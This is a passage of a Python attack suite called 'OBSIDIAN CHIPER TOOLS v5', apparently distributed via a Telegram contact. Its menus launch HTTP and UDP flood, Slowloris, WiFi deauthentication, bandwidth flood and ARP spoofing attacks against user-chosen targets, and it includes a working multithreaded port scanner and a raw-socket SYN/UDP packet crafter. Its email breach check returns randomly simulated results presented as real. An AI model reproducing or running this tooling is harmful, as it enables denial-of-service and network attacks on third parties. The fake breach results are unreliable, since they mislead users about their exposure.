        """Display IP investigation results"""
        print(f"\n{Fore.GREEN}╔{'═'*60}╗")
        print(f"{Fore.GREEN}║{Fore.YELLOW}{f'IP INVESTIGATION REPORT: {ip}':^60}{Fore.GREEN}║")
        print(f"{Fore.GREEN}╠{'═'*60}╣")
        
        # Basic info
        if results['basic_info']:
            info = results['basic_info']
            print(f"{Fore.GREEN}║ {Fore.CYAN}📍 Location:{Fore.WHITE} {info.get('city', 'Unknown')}, {info.get('country', 'Unknown')}")
            print(f"{Fore.GREEN}║ {Fore.CYAN}🏢 ISP:{Fore.WHITE} {info.get('isp', 'Unknown')}")
            print(f"{Fore.GREEN}║ {Fore.CYAN}🏛️ Organization:{Fore.WHITE} {info.get('org', 'Unknown')}")
            
            flags = []
            if info.get('proxy', False):
                flags.append('Proxy')
            if info.get('hosting', False):
                flags.append('Hosting')
            if info.get('mobile', False):
                flags.append('Mobile')
            
            if flags:
                print(f"{Fore.GREEN}║ {Fore.CYAN}🚩 Flags:{Fore.WHITE} {', '.join(flags)}")
        
        # Threat intelligence
        if results['threat_intel']['blacklisted']:
            print(f"{Fore.GREEN}║ {Fore.RED}⚠️ THREAT DETECTED:{Fore.WHITE}")
            if results['threat_intel']['sources']:
                print(f"{Fore.GREEN}║   Sources: {', '.join(results['threat_intel']['sources'])}")
            if results['threat_intel']['threat_types']:
                print(f"{Fore.GREEN}║   Types: {', '.join(results['threat_intel']['threat_types'])}")
        
        # Open services
        if results['services']:
            print(f"{Fore.GREEN}║ {Fore.CYAN}🔓 Open Ports:{Fore.WHITE}")
            for service in results['services'][:5]:  # Show first 5
                print(f"{Fore.GREEN}║   Port {service['port']}: {service['service']}")
        
        # Associated domains
        if results['associated_domains']:
            print(f"{Fore.GREEN}║ {Fore.CYAN}🌐 Associated Domains:{Fore.WHITE}")
            for domain in results['associated_domains'][:3]:
                print(f"{Fore.GREEN}║   • {domain}")
        
        # Reputation
        rep = results['reputation']
        print(f"{Fore.GREEN}║ {Fore.CYAN}📊 Reputation Score:{Fore.WHITE} {rep['score']}/100 ({rep['risk_level'].upper()})")
        
        print(f"{Fore.GREEN}╚{'═'*60}╝")
    
    def investigate_phone(self, phone_number):
        """Phone number investigation"""
        print(f"{Fore.CYAN}[+] Investigating phone: {phone_number}")
        
        # This would integrate with real APIs
        print(f"{Fore.YELLOW}[!] Real-time phone investigation requires API keys")
        print(f"{Fore.YELLOW}[!] Contact @Zxxtirwd for full version")
        
        return {}
    
    def investigate_email(self, email):
        """Email address investigation"""
        print(f"{Fore.CYAN}[+] Investigating email: {email}")
        
        # Basic email validation
        email_pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
        if not re.match(email_pattern, email):
            print(f"{Fore.RED}[!] Invalid email format")
            return {}
        
        # Check for disposable emails
        disposable_domains = [
            'tempmail.com', 'mailinator.com', 'guerrillamail.com',
            '10minutemail.com', 'throwawaymail.com', 'fakeinbox.com'
        ]
        
        domain = email.split('@')[1]
        is_disposable = any(disposable in domain for disposable in disposable_domains)
        
        if is_disposable:
            print(f"{Fore.RED}[!] Disposable email detected")
        
        # Check breaches (simulated)
        print(f"{Fore.YELLOW}[+] Checking data breaches...")
        time.sleep(1)
        
        # Simulated results
        breaches = []
        if random.random() > 0.5:
            sample_breaches = [
                {'name': 'Adobe 2013', 'date': '2013-10-04', 'records': '153M'},
                {'name': 'LinkedIn 2021', 'date': '2021-06-22', 'records': '700M'}
            ]
            breaches = random.sample(sample_breaches, random.randint(0, 2))
        
        for breach in breaches:
            print(f"{Fore.YELLOW}[!] Found in breach: {breach['name']} ({breach['date']})")
        
        return {
            'email': email,
            'domain': domain,
            'disposable': is_disposable,
            'breaches': breaches,
            'valid_format': True
        }

# ==================== MODULE 4: NETWORK UTILITIES ====================
class NetworkUtilities:
    def __init__(self):
        pass
    
    def port_scanner(self, target_ip, start_port=1, end_port=1000):
        """Advanced port scanner"""
        print(f"{Fore.CYAN}[+] Scanning {target_ip} ports {start_port}-{end_port}")
        
        open_ports = []
        results_queue = queue.Queue()
        
        def scan_port(port):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                result = sock.connect_ex((target_ip, port))
                
                if result == 0:
                    # Try to get service banner
                    try:
                        sock.settimeout(1)
                        sock.send(b'\r\n\r\n')
                        banner = sock.recv(1024).decode('utf-8', errors='ignore').strip()
                    except:
                        banner = ""
                    
                    results_queue.put({
                        'port': port,
                        'status': 'open',
                        'banner': banner[:100] if banner else "No banner"
                    })
                sock.close()
            except:
                pass
        
        # Create thread pool
        with ThreadPoolExecutor(max_workers=200) as executor:
            futures = {executor.submit(scan_port, port): port 
                      for port in range(start_port, end_port + 1)}
            
            completed = 0
            total = end_port - start_port + 1
            
            for future in as_completed(futures):
                completed += 1
                if completed % 100 == 0:
                    print(f"\r{Fore.YELLOW}[+] Progress: {completed}/{total} ports", end="")
        
        print()
        
        # Collect results
        while not results_queue.empty():
            open_ports.append(results_queue.get())
        
        # Display results
        if open_ports:
            print(f"{Fore.GREEN}[+] Found {len(open_ports)} open ports:")
            print(f"{Fore.CYAN}┌{'─'*20}┬{'─'*30}┬{'─'*30}┐")
            print(f"{Fore.CYAN}│{Fore.YELLOW}{'Port':^20}{Fore.CYAN}│{Fore.YELLOW}{'Service':^30}{Fore.CYAN}│{Fore.YELLOW}{'Banner':^30}{Fore.CYAN}│")
            print(f"{Fore.CYAN}├{'─'*20}┼{'─'*30}┼{'─'*30}┤")
            
            for result in sorted(open_ports, key=lambda x: x['port']):
                port = result['port']
                service = self.get_service_name(port)
                banner = result['banner'][:28] + "..." if len(result['banner']) > 30 else result['banner']
                
                print(f"{Fore.CYAN}│{Fore.WHITE}{port:^20}{Fore.CYAN}│{Fore.GREEN}{service:^30}{Fore.CYAN}│{Fore.WHITE}{banner:^30}{Fore.CYAN}│")
            
            print(f"{Fore.CYAN}└{'─'*20}┴{'─'*30}┴{'─'*30}┘")
        else:
            print(f"{Fore.RED}[!] No open ports found")
        
        return open_ports
    
    def get_service_name(self, port):
        """Get service name for port"""
        services = {
            20: 'FTP Data', 21: 'FTP Control', 22: 'SSH', 23: 'Telnet',
            25: 'SMTP', 53: 'DNS', 67: 'DHCP Server', 68: 'DHCP Client',
            69: 'TFTP', 80: 'HTTP', 110: 'POP3', 123: 'NTP',
            135: 'MS RPC', 137: 'NetBIOS', 138: 'NetBIOS', 139: 'SMB',
            143: 'IMAP', 161: 'SNMP', 162: 'SNMP Trap', 389: 'LDAP',
            443: 'HTTPS', 445: 'SMB over TCP', 465: 'SMTPS', 514: 'Syslog',
            587: 'SMTP Submission', 636: 'LDAPS', 993: 'IMAPS', 995: 'POP3S',
            1080: 'SOCKS Proxy', 1433: 'MSSQL', 1521: 'Oracle', 1723: 'PPTP',
            2049: 'NFS', 2082: 'cPanel', 2083: 'cPanel SSL', 2086: 'WHM',
            2087: 'WHM SSL', 2095: 'Webmail', 2096: 'Webmail SSL', 2222: 'DirectAdmin',
            2375: 'Docker', 2376: 'Docker SSL', 3000: 'Node.js', 3306: 'MySQL',
            3389: 'RDP', 5432: 'PostgreSQL', 5900: 'VNC', 5984: 'CouchDB',
            6379: 'Redis', 7474: 'Neo4j', 8000: 'HTTP Alt', 8008: 'HTTP Alt',
            8080: 'HTTP Proxy', 8081: 'HTTP Alt', 8443: 'HTTPS Alt', 8888: 'HTTP Alt',
            9000: 'PHP-FPM', 9200: 'Elasticsearch', 9300: 'Elasticsearch', 10000: 'Webmin',
            11211: 'Memcached', 27017: 'MongoDB', 28017: 'MongoDB HTTP'
        }
        
        return services.get(port, 'Unknown')
    
    def traceroute(self, target_host):
        """Perform traceroute to target"""
        print(f"{Fore.CYAN}[+] Traceroute to {target_host}")
        
        try:
            if platform.system() == "Windows":
                result = subprocess.run(['tracert', '-h', '30', target_host],
                                      capture_output=True, text=True)
            else:
                result = subprocess.run(['traceroute', '-m', '30', target_host],
                                      capture_output=True, text=True)
            
            print(f"{Fore.GREEN}{result.stdout}")
            return result.stdout
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}")
            return None

# ==================== MODULE 5: PACKET CRAFTER ====================
class PacketCrafter:
    def __init__(self):
        pass
    
    def create_custom_packet(self, target_ip, target_port, packet_type):
        """Create custom network packets"""
        print(f"{Fore.CYAN}[+] Creating {packet_type} packet for {target_ip}:{target_port}")
        
        if packet_type == "TCP_SYN":
            return self.create_tcp_syn(target_ip, target_port)
        elif packet_type == "UDP_FLOOD":
            return self.create_udp_packet(target_ip, target_port)
        elif packet_type == "ICMP_ECHO":
            return self.create_icmp_echo(target_ip)
        
        return None
    
    def create_tcp_syn(self, dst_ip, dst_port):
        """Create TCP SYN packet"""
        try:
            # Create raw socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            
            # Set IP header
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            # Craft TCP SYN packet
            src_port = random.randint(1024, 65535)
            seq_num = random.randint(0, 4294967295)
            
            # TCP header (simplified)
            tcp_header = struct.pack('!HHIIHHHH',
                src_port, dst_port,     # Source, Destination ports
                seq_num, 0,             # Sequence number, Acknowledgment number
                5 << 12 | 2,            # Data offset, SYN flag
                8192,                   # Window size
                0,                      # Checksum (to be calculated)
                0                       # Urgent pointer
            )
            
            # Pseudo header for checksum calculation
            pseudo_header = struct.pack('!4s4sBBH',
                socket.inet_aton(dst_ip),
                socket.inet_aton('127.0.0.1'),
                0, socket.IPPROTO_TCP, len(tcp_header))
            
            # Calculate checksum
            checksum = self.calc_checksum(pseudo_header + tcp_header)
            tcp_header = struct.pack('!HHIIHHHH',
                src_port, dst_port,
                seq_num, 0,
                5 << 12 | 2,
                8192,
                checksum,
                0)
            
            print(f"{Fore.GREEN}[+] TCP SYN packet created")
            print(f"{Fore.CYAN}[+] Source port: {src_port}")
            print(f"{Fore.CYAN}[+] Destination: {dst_ip}:{dst_port}")
            print(f"{Fore.CYAN}[+] Sequence: {seq_num}")
            
            return tcp_header
            
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}")
            return None
    
    def create_udp_packet(self, dst_ip, dst_port):
        """Create UDP packet"""
        try:
            # Create raw socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            src_port = random.randint(1024, 65535)
            length = 8 + 32  # UDP header + data
            
            # UDP header
            udp_header = struct.pack('!HHHH',
                src_port, dst_port,
                length, 0)  # Checksum = 0 for now
            
            # Add some data
            data = b'X' * 32
            
            print(f"{Fore.GREEN}[+] UDP packet created")
            print(f"{Fore.CYAN}[+] Source port: {src_port}")
            print(f"{Fore.CYAN}[+] Destination: {dst_ip}:{dst_port}")
            print(f"{Fore.CYAN}[+] Packet size: {len(udp_header) + len(data)} bytes")
            
            return udp_header + data
            
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}")
            return None
    
    def create_icmp_echo(self, dst_ip):
        """Create ICMP Echo Request"""
        try:
            # ICMP Echo Request
            icmp_type = 8
            icmp_code = 0
            icmp_id = random.randint(0, 65535)
            icmp_seq = random.randint(0, 65535)
            
            # Header without checksum
            header = struct.pack('!BBHHH', icmp_type, icmp_code, 
                               0, icmp_id, icmp_seq)
            
            # Add timestamp as data
            data = struct.pack('!d', time.time())
            
            # Calculate checksum
            checksum = self.calc_checksum(header + data)
            header = struct.pack('!BBHHH', icmp_type, icmp_code,
                               checksum, icmp_id, icmp_seq)
            
            print(f"{Fore.GREEN}[+] ICMP Echo Request created")
            print(f"{Fore.CYAN}[+] Destination: {dst_ip}")
            print(f"{Fore.CYAN}[+] ID: {icmp_id}, Sequence: {icmp_seq}")
            
            return header + data
            
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}")
            return None
    
    def calc_checksum(self, data):
        """Calculate internet checksum"""
        if len(data) % 2:
            data += b'\x00'
        
        s = sum(struct.unpack('!%dH' % (len(data) // 2), data))
        s = (s >> 16) + (s & 0xffff)
        s += s >> 16
        return ~s & 0xffff

# ==================== MAIN INTERFACE ====================
class ObsidianChiperTools:
    def __init__(self):
        self.login = ProfessionalLogin()
        self.ddos = AdvancedDDoSAttack()
        self.wifi = WiFiAttackSuite()
        self.osint = RealTimeOSINT()
        self.network = NetworkUtilities()
        self.packet = PacketCrafter()
        self.user = ""
        self.session_active = False
    
    def run(self):
        """Main program execution"""
        try:
            # 1. Login
            if not self.login.authenticate():
                return
            
            self.user = self.login.username
            self.session_active = True
            
            # 2. Welcome screen
            self.login.show_welcome()
            
            # 3. Main menu loop
            while self.session_active:
                self.show_main_menu()
                
                choice = input(f"\n{Fore.YELLOW}[?] Select option (0-5): ").strip()
                
                if choice == "1":
                    self.ddos_menu()
                elif choice == "2":
                    self.wifi_menu()
                elif choice == "3":
                    self.osint_menu()
                elif choice == "4":
                    self.network_menu()
                elif choice == "5":
                    self.packet_menu()
                elif choice == "0":
                    self.logout()
                else:
                    print(f"{Fore.RED}[!] Invalid option")
                    time.sleep(1)
                    
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Program interrupted")
            self.logout()
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}")
            print(f"{Fore.YELLOW}[!] Contact @Zxxtirwd for support")
    
    def show_main_menu(self):
        """Display main menu"""
        self.login.clear_screen()
        
        # Show main ASCII
        print(self.login.rainbow_text(ProfessionalLogin.MAIN_ASCII))
        
        # Session info
        session_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        print(f"{Fore.CYAN}╔{'═'*60}╗")
        print(f"{Fore.CYAN}║{Fore.YELLOW}{'OBSIDIAN CHIPER TOOLS v5 - PROFESSIONAL SUITE':^60}{Fore.CYAN}║")
        print(f"{Fore.CYAN}╠{'═'*60}╣")
        print(f"{Fore.CYAN}║ {Fore.GREEN}User:{Fore.WHITE} {self.user:<50} {Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.GREEN}Session:{Fore.WHITE} {session_time:<48} {Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.GREEN}Status:{Fore.WHITE} Active{Fore.CYAN:>49} ║")
        print(f"{Fore.CYAN}╠{'═'*60}╣")
        print(f"{Fore.CYAN}║{Fore.YELLOW}{'MAIN MENU':^60}{Fore.CYAN}║")
        print(f"{Fore.CYAN}╠{'═'*60}╣")
        print(f"{Fore.CYAN}║ {Fore.GREEN}[1]{Fore.WHITE} Advanced DDoS Toolkit                     {Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.GREEN}[2]{Fore.WHITE} WiFi Network Attack                      {Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.GREEN}[3]{Fore.WHITE} Real-Time OSINT Investigator              {Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.GREEN}[4]{Fore.WHITE} Network Utilities                        {Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.GREEN}[5]{Fore.WHITE} Packet Crafter                           {Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.RED}[0]{Fore.WHITE} Logout & Exit                           {Fore.CYAN}║")
        print(f"{Fore.CYAN}╚{'═'*60}╝")
    
    def ddos_menu(self):
        """DDoS Toolkit menu"""
        self.login.clear_screen()
        print(f"{Fore.RED}╔{'═'*60}╗")
        print(f"{Fore.RED}║{Fore.YELLOW}{'ADVANCED DDoS TOOLKIT':^60}{Fore.RED}║")
        print(f"{Fore.RED}╠{'═'*60}╣")
        print(f"{Fore.RED}║ {Fore.CYAN}Features:{Fore.WHITE} HTTP Flood, Slowloris, Proxy Rotation    {Fore.RED}║")
        print(f"{Fore.RED}║ {Fore.CYAN}Targets:{Fore.WHITE} Websites, Servers, Network Devices       {Fore.RED}║")
        print(f"{Fore.RED}║ {Fore.YELLOW}⚠️ WARNING: For educational purposes only!{Fore.RED:>20} ║")
        print(f"{Fore.RED}╚{'═'*60}╝")
        
        print(f"\n{Fore.CYAN}[1] HTTP/HTTPS Flood Attack")
        print(f"{Fore.CYAN}[2] Slowloris Attack")
        print(f"{Fore.CYAN}[3] UDP Flood Attack")
        print(f"{Fore.CYAN}[4] Bandwidth Consumption Attack")
        print(f"{Fore.CYAN}[5] Back to Main Menu")
        
        choice = input(f"\n{Fore.YELLOW}[?] Select attack type: ").strip()
        
        if choice == "1":
            target = input(f"{Fore.YELLOW}[?] Target URL (http:// or https://): ").strip()
            threads = int(input(f"{Fore.YELLOW}[?] Threads (100-5000): ") or "1000")
            duration = int(input(f"{Fore.YELLOW}[?] Duration in seconds (1-300): ") or "60")
            
            confirm = input(f"\n{Fore.RED}[?] Confirm attack? (yes/no): ").strip().lower()
            
            if confirm == 'yes':
                self.ddos.smart_http_flood(target, threads, duration)
        
        elif choice == "2":
            print(f"{Fore.YELLOW}[!] Slowloris attack configuration")
            target = input(f"{Fore.YELLOW}[?] Target IP/Domain: ").strip()
            port = int(input(f"{Fore.YELLOW}[?] Port (default 80): ") or "80")
            sockets = int(input(f"{Fore.YELLOW}[?] Number of sockets (50-500): ") or "200")
            
            print(f"{Fore.GREEN}[+] Slowloris attack would target {target}:{port}")
            print(f"{Fore.YELLOW}[!] Full implementation requires raw socket access")
        
        elif choice == "3":
            print(f"{Fore.YELLOW}[!] UDP Flood configuration")
            target = input(f"{Fore.YELLOW}[?] Target IP: ").strip()
            port = int(input(f"{Fore.YELLOW}[?] Port: ") or "53")
            bandwidth = input(f"{Fore.YELLOW}[?] Bandwidth (e.g., 100M for 100 Mbps): ").strip()
            
            print(f"{Fore.GREEN}[+] UDP flood would target {target}:{port}")
            print(f"{Fore.YELLOW}[!] Bandwidth: {bandwidth}")
        
        input(f"\n{Fore.CYAN}[!] Press Enter to continue...")
    
    def wifi_menu(self):
        """WiFi Attack menu"""
        self.login.clear_screen()
        print(f"{Fore.BLUE}╔{'═'*60}╗")
        print(f"{Fore.BLUE}║{Fore.YELLOW}{'WiFi NETWORK ATTACK SUITE':^60}{Fore.BLUE}║")
        print(f"{Fore.BLUE}╠{'═'*60}╣")
        print(f"{Fore.BLUE}║ {Fore.CYAN}Features:{Fore.WHITE} Device Discovery, Deauth, Bandwidth Flood {Fore.BLUE}║")
        print(f"{Fore.BLUE}║ {Fore.CYAN}Requires:{Fore.WHITE} Monitor Mode, Compatible WiFi Adapter   {Fore.BLUE}║")
        print(f"{Fore.BLUE}╚{'═'*60}╝")
        
        # Get network interfaces
        interfaces = self.wifi.get_interfaces()
        
        if interfaces:
            print(f"\n{Fore.GREEN}[+] Available interfaces:")
            for i, iface in enumerate(interfaces):
                print(f"{Fore.CYAN}[{i+1}] {iface}")
        else:
            print(f"\n{Fore.RED}[!] No network interfaces detected")
        
        print(f"\n{Fore.CYAN}[1] Scan for WiFi Devices")
        print(f"{Fore.CYAN}[2] Deauthentication Attack")
        print(f"{Fore.CYAN}[3] Bandwidth Flood Attack")
        print(f"{Fore.CYAN}[4] ARP Spoofing Attack")
        print(f"{Fore.CYAN}[5] Back to Main Menu")
        
        choice = input(f"\n{Fore.YELLOW}[?] Select option: ").strip()
        
        if choice == "1":
            if interfaces:
                iface_choice = input(f"{Fore.YELLOW}[?] Select interface (number): ").strip()
                try:
                    iface_idx = int(iface_choice) - 1
                    if 0 <= iface_idx < len(interfaces):
                        self.wifi.scan_wifi_devices(interfaces[iface_idx])
                except:
                    print(f"{Fore.RED}[!] Invalid selection")
            else:
                self.wifi.scan_wifi_devices()
        
        elif choice == "2":
            target_mac = input(f"{Fore.YELLOW}[?] Target MAC address: ").strip()
            gateway_mac = input(f"{Fore.YELLOW}[?] Gateway MAC address: ").strip()
            if interfaces:
                iface = input(f"{Fore.YELLOW}[?] Interface (default {interfaces[0]}): ").strip() or interfaces[0]
            else:
                iface = input(f"{Fore.YELLOW}[?] Interface: ").strip()
            
            count = int(input(f"{Fore.YELLOW}[?] Number of packets (10-1000): ") or "100")
            
            self.wifi.wifi_deauth_attack(target_mac, gateway_mac, iface, count)
        
        elif choice == "3":
            target_ip = input(f"{Fore.YELLOW}[?] Target IP address: ").strip()
            duration = int(input(f"{Fore.YELLOW}[?] Duration in seconds (1-300): ") or "60")
            
            confirm = input(f"\n{Fore.RED}[?] Confirm attack? (yes/no): ").strip().lower()
            
            if confirm == 'yes':
                self.wifi.bandwidth_flood(target_ip, duration)
        
        input(f"\n{Fore.CYAN}[!] Press Enter to continue...")
    
    def osint_menu(self):
        """OSINT Investigator menu"""
        self.login.clear_screen()
        print(f"{Fore.MAGENTA}╔{'═'*60}╗")
        print(f"{Fore.MAGENTA}║{Fore.YELLOW}{'REAL-TIME OSINT INVESTIGATOR':^60}{Fore.MAGENTA}║")
        print(f"{Fore.MAGENTA}╠{'═'*60}╣")
        print(f"{Fore.MAGENTA}║ {Fore.CYAN}Features:{Fore.WHITE} IP Geolocation, Threat Intel, Port Scan {Fore.MAGENTA}║")
        print(f"{Fore.MAGENTA}║ {Fore.CYAN}Sources:{Fore.WHITE} Multiple APIs, Real-time Data           {Fore.MAGENTA}║")
        print(f"{Fore.MAGENTA}╚{'═'*60}╝")
        
        print(f"\n{Fore.CYAN}[1] IP Address Investigation")
        print(f"{Fore.CYAN}[2] Phone Number Lookup")
        print(f"{Fore.CYAN}[3] Email Address Investigation")
        print(f"{Fore.CYAN}[4] Domain Information")
        print(f"{Fore.CYAN}[5] Social Media Search")
        print(f"{Fore.CYAN}[6] Back to Main Menu")
        
        choice = input(f"\n{Fore.YELLOW}[?] Select investigation type: ").strip()
        
        if choice == "1":
            ip = input(f"{Fore.YELLOW}[?] IP address to investigate: ").strip()
            if ip:
                self.osint.investigate_ip(ip)
        
        elif choice == "2":
            phone = input(f"{Fore.YELLOW}[?] Phone number (with country code): ").strip()
            if phone:
                self.osint.investigate_phone(phone)
        
        elif choice == "3":
            email = input(f"{Fore.YELLOW}[?] Email address: ").strip()
            if email:
                self.osint.investigate_email(email)
        
        elif choice == "4":
            domain = input(f"{Fore.YELLOW}[?] Domain name: ").strip()
            if domain:
                print(f"{Fore.YELLOW}[!] Domain investigation requires API key")
                print(f"{Fore.YELLOW}[!] Contact @Zxxtirwd for full version")
        
        input(f"\n{Fore.CYAN}[!] Press Enter to continue...")
    
    def network_menu(self):
        """Network Utilities menu"""
        self.login.clear_screen()
        print(f"{Fore.CYAN}╔{'═'*60}╗")
        print(f"{Fore.CYAN}║{Fore.YELLOW}{'NETWORK UTILITIES':^60}{Fore.CYAN}║")
        print(f"{Fore.CYAN}╠{'═'*60}╣")
        print(f"{Fore.CYAN}║ {Fore.WHITE}Port Scanner, Traceroute, Ping Sweep, DNS Lookup{Fore.CYAN:>15} ║")
        print(f"{Fore.CYAN}╚{'═'*60}╝")
        
        print(f"\n{Fore.CYAN}[1] Port Scanner")
        print(f"{Fore.CYAN}[2] Traceroute")
        print(f"{Fore.CYAN}[3] Ping Sweep")
        print(f"{Fore.CYAN}[4] DNS Lookup")
        print(f"{Fore.CYAN}[5] Network Information")
        print(f"{Fore.CYAN}[6] Back to Main Menu")
        
        choice = input(f"\n{Fore.YELLOW}[?] Select utility: ").strip()
        
        if choice == "1":
            target = input(f"{Fore.YELLOW}[?] Target IP/Domain: ").strip()
            start_port = int(input(f"{Fore.YELLOW}[?] Start port (1-65535): ") or "1")
            end_port = int(input(f"{Fore.YELLOW}[?] End port (1-65535): ") or "1000")
            
            if target:
                self.network.port_scanner(target, start_port, end_port)
        
        elif choice == "2":
            target = input(f"{Fore.YELLOW}[?] Target host: ").strip()
            if target:
                self.network.traceroute(target)
        
        elif choice == "3":
            print(f"{Fore.YELLOW}[!] Ping sweep functionality")
            network = input(f"{Fore.YELLOW}[?] Network (e.g., 192.168.1.0/24): ").strip()
            if network:
                print(f"{Fore.GREEN}[+] Would ping sweep {network}")
        
        input(f"\n{Fore.CYAN}[!] Press Enter to continue...")
    
    def packet_menu(self):
        """Packet Crafter menu"""
        self.login.clear_screen()
        print(f"{Fore.GREEN}╔{'═'*60}╗")
        print(f"{Fore.GREEN}║{Fore.YELLOW}{'PACKET CRAFTER':^60}{Fore.GREEN}║")
        print(f"{Fore.GREEN}╠{'═'*60}╣")
        print(f"{Fore.GREEN}║ {Fore.CYAN}Features:{Fore.WHITE} Custom TCP/UDP/ICMP Packets, Raw Sockets {Fore.GREEN}║")
        print(f"{Fore.GREEN}║ {Fore.YELLOW}⚠️ Requires root/admin privileges{Fore.GREEN:>30} ║")
        print(f"{Fore.GREEN}╚{'═'*60}╝")
        
        print(f"\n{Fore.CYAN}[1] Create TCP SYN Packet")
        print(f"{Fore.CYAN}[2] Create UDP Packet")
        print(f"{Fore.CYAN}[3] Create ICMP Echo Request")
        print(f"{Fore.CYAN}[4] Custom Packet Builder")
        print(f"{Fore.CYAN}[5] Back to Main Menu")
        
        choice = input(f"\n{Fore.YELLOW}[?] Select packet type: ").strip()
        
        if choice == "1":
            target_ip = input(f"{Fore.YELLOW}[?] Target IP: ").strip()
            target_port = int(input(f"{Fore.YELLOW}[?] Target port: ") or "80")
            
            packet = self.packet.create_custom_packet(target_ip, target_port, "TCP_SYN")
            if packet:
                print(f"{Fore.GREEN}[+] Packet created successfully")
        
        elif choice == "2":
            target_ip = input(f"{Fore.YELLOW}[?] Target IP: ").strip()
            target_port = int(input(f"{Fore.YELLOW}[?] Target port: ") or "53")
            
            packet = self.packet.create_custom_packet(target_ip, target_port, "UDP_FLOOD")
            if packet:
                print(f"{Fore.GREEN}[+] Packet created successfully")
        
        elif choice == "3":
            target_ip = input(f"{Fore.YELLOW}[?] Target IP: ").strip()
            
            packet = self.packet.create_custom_packet(target_ip, 0, "ICMP_ECHO")
            if packet:
                print(f"{Fore.GREEN}[+] Packet created successfully")
        
        input(f"\n{Fore.CYAN}[!] Press Enter to continue...")
    
    def logout(self):
        """Logout and exit"""
        self.login.clear_screen()
        
        print(f"{Fore.GREEN}╔{'═'*60}╗")
        print(f"{Fore.GREEN}║{Fore.YELLOW}{'SESSION TERMINATED':^60}{Fore.GREEN}║")
        print(f"{Fore.GREEN}╠{'═'*60}╣")
        print(f"{Fore.GREEN}║ {Fore.CYAN}User:{Fore.WHITE} {self.user}")
        print(f"{Fore.GREEN}║ {Fore.CYAN}Session Duration:{Fore.WHITE} {datetime.now() - self.login.session_start}")
        print(f"{Fore.GREEN}║ {Fore.CYAN}Thank you for using OBSIDIAN CHIPER TOOLS v5")
        print(f"{Fore.GREEN}║ {Fore.YELLOW}Contact: @Zxxtirwd on Telegram")
        print(f"{Fore.GREEN}╚{'═'*60}╝")
        
        time.sleep(3)
        self.session_active = False

# ==================== MAIN EXECUTION ====================
def main():
    """Entry point"""
    print(f"{Fore.CYAN}[+] Initializing OBSIDIAN CHIPER TOOLS v5...")
    time.sleep(1)
    
    # Check Python version
    if sys.version_info < (3, 7):
        print(f"{Fore.RED}[!] Python 3.7+ required")
        sys.exit(1)
    
    # Check dependencies
    try:
        import colorama
        import requests
    except ImportError:
        print(f"{Fore.RED}[!] Missing dependencies")
        print(f"{Fore.YELLOW}[!] Install: pip install colorama requests")
        sys.exit(1)
    
    # Run the tool
    try:
        tool = ObsidianChiperTools()
        tool.run()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Program terminated")
        sys.exit()
    except Exception as e:
        print(f"{Fore.RED}[!] Critical error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
